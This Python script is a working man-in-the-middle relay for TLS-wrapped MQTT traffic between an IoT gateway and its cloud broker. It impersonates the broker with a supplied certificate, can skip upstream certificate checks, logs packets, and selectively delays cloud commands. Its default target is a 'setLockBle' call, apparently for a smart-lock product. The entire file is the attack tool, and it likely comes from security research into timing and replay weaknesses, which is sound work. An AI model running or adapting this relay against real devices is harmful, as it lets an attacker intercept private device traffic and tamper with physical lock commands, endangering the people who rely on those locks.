#!/usr/bin/env python3
import argparse
import errno
import json
import socket
import ssl
import threading
import time

from tls_mqtt_probe import (
    compact_publish_summary,
    connect_upstream,
    log_mqtt_packet,
    packet_bytes,
    parse_publish,
    read_mqtt_packet,
    shutdown_mqtt,
    close_mqtt,
    send_mqtt,
    should_log_packet,
)


def now():
    return time.strftime("%H:%M:%S")


def send_packet(conn, send_lock, packet):
    with send_lock:
        return send_mqtt(conn, packet)


def is_delayed_publish(packet, match_func):
    packet_type, flags, _remaining, _encoded_len, payload = packet
    if packet_type != 3:
        return False, None

    parsed = parse_publish(flags, payload)
    topic = parsed.get("topic") or ""
    if "/call" not in topic:
        return False, None

    try:
        data = json.loads(parsed.get("payload_text", "").rstrip("\x00"))
    except json.JSONDecodeError:
        return False, None

    if data.get("func") != match_func:
        return False, data
    return True, data


def delayed_send(dst, dst_lock, packet, delay_seconds, command_index, data):
    msg_id = data.get("msgId")
    timestamp = data.get("timestamp")
    print(
        f"[{now()}] delay#{command_index} sleeping {delay_seconds:.3f}s "
        f"before forwarding func={data.get('func')} msgId={msg_id} timestamp={timestamp}",
        flush=True,
    )
    time.sleep(delay_seconds)
    packet_type, flags, _remaining, _encoded_len, payload = packet
    try:
        if not send_packet(dst, dst_lock, packet_bytes(packet_type, flags, payload)):
            raise ConnectionError("destination closed")
        print(
            f"[{now()}] delay#{command_index} forwarded func={data.get('func')} "
            f"msgId={msg_id} timestamp={timestamp}",
            flush=True,
        )
    except (ConnectionError, OSError) as exc:
        print(f"[{now()}] delay#{command_index} forward failed: {exc}", flush=True)


def relay_loop(
    src,
    dst,
    dst_lock,
    direction,
    verbose_payloads,
    interesting_only,
    delay_seconds,
    match_func,
    delay_once,
    delay_state,
):
    while True:
        packet = read_mqtt_packet(src)
        if packet is None:
            print(f"[{now()}] {direction} closed", flush=True)
            shutdown_mqtt(dst)
            return

        if should_log_packet(direction, packet, interesting_only):
            log_mqtt_packet(direction, packet, verbose_payloads)

        packet_type, flags, _remaining, _encoded_len, payload = packet
        should_delay = False
        data = None
        if direction == "cloud -> gateway":
            should_delay, data = is_delayed_publish(packet, match_func)
            if should_delay:
                with delay_state["lock"]:
                    if delay_once and delay_state["count"] > 0:
                        should_delay = False
                    else:
                        delay_state["count"] += 1
                        command_index = delay_state["count"]

        if should_delay:
            print(
                f"[{now()}] captured delayed command delay#{command_index}: "
                f"{compact_publish_summary(flags, payload)}",
                flush=True,
            )
            threading.Thread(
                target=delayed_send,
                args=(dst, dst_lock, packet, delay_seconds, command_index, data),
                daemon=True,
            ).start()
            continue

        if not send_packet(dst, dst_lock, packet_bytes(packet_type, flags, payload)):
            print(f"[{now()}] {direction} forward failed", flush=True)
            shutdown_mqtt(src)
            shutdown_mqtt(dst)
            return


def handle_client(raw_conn, addr, context, args):
    print(f"[{now()}] tcp accepted from {addr[0]}:{addr[1]}", flush=True)
    downstream = None
    upstream = None
    try:
        downstream = context.wrap_socket(raw_conn, server_side=True)
        print(
            f"[{now()}] downstream tls ok from {addr[0]}:{addr[1]} "
            f"cipher={downstream.cipher()} version={downstream.version()}",
            flush=True,
        )
        upstream = connect_upstream(
            args.relay_upstream_host,
            args.relay_upstream_port,
            args.relay_server_name,
            args.insecure_upstream_tls,
        )

        downstream_lock = threading.Lock()
        upstream_lock = threading.Lock()
        delay_state = {"count": 0, "lock": threading.Lock()}

        threads = [
            threading.Thread(
                target=relay_loop,
                args=(
                    downstream,
                    upstream,
                    upstream_lock,
                    "gateway -> cloud",
                    args.verbose_payloads,
                    args.interesting_only,
                    args.delay_seconds,
                    args.match_func,
                    args.delay_once,
                    delay_state,
                ),
                daemon=True,
            ),
            threading.Thread(
                target=relay_loop,
                args=(
                    upstream,
                    downstream,
                    downstream_lock,
                    "cloud -> gateway",
                    args.verbose_payloads,
                    args.interesting_only,
                    args.delay_seconds,
                    args.match_func,
                    args.delay_once,
                    delay_state,
                ),
                daemon=True,
            ),
        ]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
    except ssl.SSLError as exc:
        print(f"[{now()}] relay tls failed: {exc}", flush=True)
    except Exception as exc:
        print(f"[{now()}] relay error: {exc}", flush=True)
    finally:
        for conn in (downstream, upstream, raw_conn):
            if conn:
                close_mqtt(conn)


def main():
    parser = argparse.ArgumentParser(description="MITM relay that delays selected cloud MQTT commands")
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=48890)
    parser.add_argument("--cert", required=True)
    parser.add_argument("--key", required=True)
    parser.add_argument("--relay-upstream-host", required=True)
    parser.add_argument("--relay-upstream-port", type=int, default=48890)
    parser.add_argument("--relay-server-name", default="mqtt-sea.idlespacetech.com")
    parser.add_argument("--insecure-upstream-tls", action="store_true")
    parser.add_argument("--delay-seconds", type=float, default=1.0)
    parser.add_argument("--match-func", default="setLockBle")
    parser.add_argument("--delay-once", action="store_true", help="delay only the first matching command")
    parser.add_argument("--verbose-payloads", action="store_true")
    parser.add_argument("--interesting-only", action="store_true")
    args = parser.parse_args()

    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(args.cert, args.key)

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((args.host, args.port))
    sock.listen(20)
    print(
        f"listening on {args.host}:{args.port}, relaying to "
        f"{args.relay_upstream_host}:{args.relay_upstream_port}, "
        f"delaying func={args.match_func} by {args.delay_seconds:.3f}s",
        flush=True,
    )

    while True:
        try:
            conn, addr = sock.accept()
        except OSError as exc:
            if exc.errno == errno.EMFILE:
                print(f"[{now()}] accept failed: too many open files; retrying", flush=True)
                time.sleep(1)
                continue
            raise
        threading.Thread(target=handle_client, args=(conn, addr, context, args), daemon=True).start()


if __name__ == "__main__":
    main()
